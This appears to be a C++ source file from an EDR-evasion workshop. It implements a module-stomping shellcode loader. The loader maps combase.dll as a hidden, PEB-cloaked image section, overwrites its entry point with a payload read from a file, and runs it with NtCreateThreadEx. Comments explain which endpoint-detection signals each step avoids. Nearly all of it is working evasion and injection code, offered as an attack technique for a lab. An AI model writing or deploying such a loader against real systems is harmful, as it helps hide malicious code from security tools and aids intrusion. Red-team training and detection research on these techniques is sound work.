// ===========================================================================
// 2.2  Module Stomping + Section Mapping (NtCreateSection + NtMapViewOfSection)
//      EDR Evasion Techniques Workshop — Part 2 (Loader: Stomping), 2.2
//      Educational / authorized lab use only.
//
// 2.1 still had two tells: LoadLibraryA registers the module (load-image
// event, PEB entry, CFG registration) and the protection flip is caught by
// the image hollowing rule. Section mapping removes the LoadLibrary half:
//
//   * open combase.dll as a FILE and map it ourselves with
//     NtCreateSection(SEC_IMAGE) + NtMapViewOfSection — no LdrLoadDll, so:
//       - DllMain never runs -> the entry-point bytes are pristine to stomp
//       - the view is NOT registered in the PEB -> invisible in the module
//         lists of Process Hacker / System Informer ("PEB cloaking", 2.2.4)
//       - no loader event for this second ("shadow") copy of the DLL
//     * the memory is still file-backed (MEM_IMAGE) -> legitimate call stacks
//     * execute by NtCreateThreadEx starting directly at the stomped entry
//       point ("native thread creation", PDF 2.2.3 step 5)
//
// BUILD:  x64 Native Tools Command Prompt for VS 2022
//         cl /EHsc /W4 2_2_stomping_section_mapping.cpp /Fe:2_2_stomping_section_mapping.exe
// RUN:    2_2_stomping_section_mapping.exe [calc.bin]
// OBSERVE:
//   * System Informer -> Memory: a second combase.dll-backed MEM_IMAGE region;
//     the Modules tab does NOT list it (no PEB registration).
//   * Thread StartAddress = combase+<entry RVA> inside the shadow copy.
//   * 2.2 still calls VirtualProtect normally — the image hollowing rule on
//     the protection flip is what Part 3 (stack spoofing) removes.
// ===========================================================================

#include "common.h"

static const wchar_t* kDecoyPath = L"C:\\Windows\\System32\\combase.dll";

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Step 0: resolve the NT APIs at runtime (no WDK ntdll.lib needed) --
    fnNtCreateSection    pNtCreateSection    = ResolveNtApi<fnNtCreateSection>("NtCreateSection");
    fnNtMapViewOfSection pNtMapViewOfSection = ResolveNtApi<fnNtMapViewOfSection>("NtMapViewOfSection");
    fnNtCreateThreadEx   pNtCreateThreadEx   = ResolveNtApi<fnNtCreateThreadEx>("NtCreateThreadEx");
    if (!pNtCreateSection || !pNtMapViewOfSection || !pNtCreateThreadEx) {
        return 1;
    }

    // ---- Step 1: Open the decoy DLL as a file (read-only, PDF 2.2.3 #1) ----
    HANDLE hFile = CreateFileW(kDecoyPath, GENERIC_READ, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        std::cerr << "[-] CreateFileW failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Opened combase.dll on disk\n";

    // ---- Step 2: Create an image section over the file ----
    // SEC_IMAGE: map with the PE's own section layout/protections.
    // PAGE_READONLY is the standard section protection for a read-only source
    // (SEC_IMAGE overrides it with per-section protections anyway).
    HANDLE hSection = nullptr;
    NTSTATUS status = pNtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr,
                                       nullptr, PAGE_READONLY, SEC_IMAGE, hFile);
    CloseHandle(hFile);  // the section keeps its own reference to the file
    if (!NT_SUCCESS(status) || !hSection) {
        std::cerr << "[-] NtCreateSection failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Section created (SEC_IMAGE)\n";

    // ---- Step 3: Map the section into THIS process ((HANDLE)-1 = current) --
    PVOID uMappedModule = nullptr;
    SIZE_T sViewSize = 0;
    status = pNtMapViewOfSection(hSection, (HANDLE)-1, &uMappedModule, 0, 0,
                                 nullptr, &sViewSize, ViewShare, 0,
                                 PAGE_EXECUTE_READWRITE);
    if (!NT_SUCCESS(status) || !uMappedModule) {
        std::cerr << "[-] NtMapViewOfSection failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Mapped shadow copy of combase.dll at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(uMappedModule) << std::dec << " ("
              << sViewSize << " bytes)\n";
    // The view is file-backed (MEM_IMAGE) but is NOT in the PEB module list —
    // that is the PEB cloaking advantage (PDF 2.2.4).

    // ---- Step 4: Parse the mapped PE headers (PDF 2.2.3 #3) ----
    auto pDos = reinterpret_cast<PIMAGE_DOS_HEADER>(uMappedModule);
    auto pNt  = reinterpret_cast<PIMAGE_NT_HEADERS64>(
        reinterpret_cast<PBYTE>(uMappedModule) + pDos->e_lfanew);
    DWORD rvaEntryPoint = pNt->OptionalHeader.AddressOfEntryPoint;
    PVOID uEntryPoint   = reinterpret_cast<PBYTE>(uMappedModule) + rvaEntryPoint;

    PIMAGE_SECTION_HEADER pSection = IMAGE_FIRST_SECTION(pNt);
    PIMAGE_SECTION_HEADER pText = nullptr;
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections; ++i) {
        if (std::strncmp(reinterpret_cast<const char*>(pSection[i].Name),
                         ".text", 5) == 0) {
            pText = &pSection[i];
            break;
        }
    }
    if (!pText || rvaEntryPoint < pText->VirtualAddress ||
        rvaEntryPoint >= pText->VirtualAddress + pText->Misc.VirtualSize) {
        std::cerr << "[-] Entry point not inside .text - aborting\n";
        return 1;
    }
    if (payload.size() >
        pText->Misc.VirtualSize - (rvaEntryPoint - pText->VirtualAddress)) {
        std::cerr << "[-] Payload too large for .text after the entry point\n";
        return 1;
    }
    std::cout << "[+] Entry point at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(uEntryPoint) << " (combase+0x"
              << rvaEntryPoint << ", inside .text)\n" << std::dec;
    // Because this is a raw SEC_IMAGE map, DllMain never ran: the entry-point
    // bytes are pristine and safe to stomp.

    // ---- Step 5: RW flip -> stomp the entry point -> restore (2.2.3 #4) ----
    DWORD dwOldProtection = 0;
    if (!VirtualProtect(uEntryPoint, payload.size(), PAGE_READWRITE, &dwOldProtection)) {
        std::cerr << "[-] VirtualProtect(RW) failed: " << GetLastError() << "\n";
        return 1;
    }
    memcpy(uEntryPoint, payload.data(), payload.size());
    DWORD dwRestored = 0;
    if (!VirtualProtect(uEntryPoint, payload.size(), dwOldProtection, &dwRestored)) {
        std::cerr << "[-] VirtualProtect(restore) failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Stomped " << payload.size() << " bytes over the entry point\n";

    // ---- Step 6: Execute via NtCreateThreadEx (2.2.3 #5) ----
    HANDLE hThread = nullptr;
    status = pNtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr, (HANDLE)-1,
                               reinterpret_cast<LPTHREAD_START_ROUTINE>(uEntryPoint),
                               nullptr, 0, 0, 0, 0, nullptr);
    if (!NT_SUCCESS(status) || !hThread) {
        std::cerr << "[-] NtCreateThreadEx failed: 0x" << std::hex << status
                  << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Thread started at combase+0x" << std::hex << rvaEntryPoint
              << std::dec << " (shadow copy: visible in the thread list, absent "
              << "from the module list)\n";

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hSection);  // the view stays mapped — the payload still lives there

    std::cout << "[+] Done\n";
    return 0;
}
